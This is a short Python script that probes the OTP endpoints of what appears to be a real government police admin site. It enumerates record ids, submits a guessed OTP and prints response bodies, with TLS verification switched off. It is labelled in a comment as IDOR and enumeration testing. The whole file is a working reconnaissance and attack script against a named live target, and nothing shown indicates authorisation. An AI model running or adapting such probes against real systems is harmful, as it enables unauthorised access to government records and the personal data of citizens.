import requests, re
requests.packages.urllib3.disable_warnings()
s = requests.Session(); s.verify = False
base = "https://admin.punepolice.gov.in"
# IDOR / enumeration on resend_otp id param
for i in [1,2,999999]:
    r = s.get(f"{base}/api/resend_otp", params={"id": i, "mobile_number": "9876500000"}, timeout=15)
    print(f"resend_otp id={i}: {r.status_code} len={len(r.text)} body={r.text[:120]!r}")
# VerifyOtpLostFound with different ids
for i in [1,2,999999]:
    r = s.post(f"{base}/api/VerifyOtpLostFound", json={"id": i, "otp": "1234"},
               headers={"Accept":"application/json","X-Requested-With":"XMLHttpRequest"}, timeout=15)
    print(f"VerifyOtp id={i}: {r.status_code} loc={r.headers.get('Location')} len={len(r.text)}")
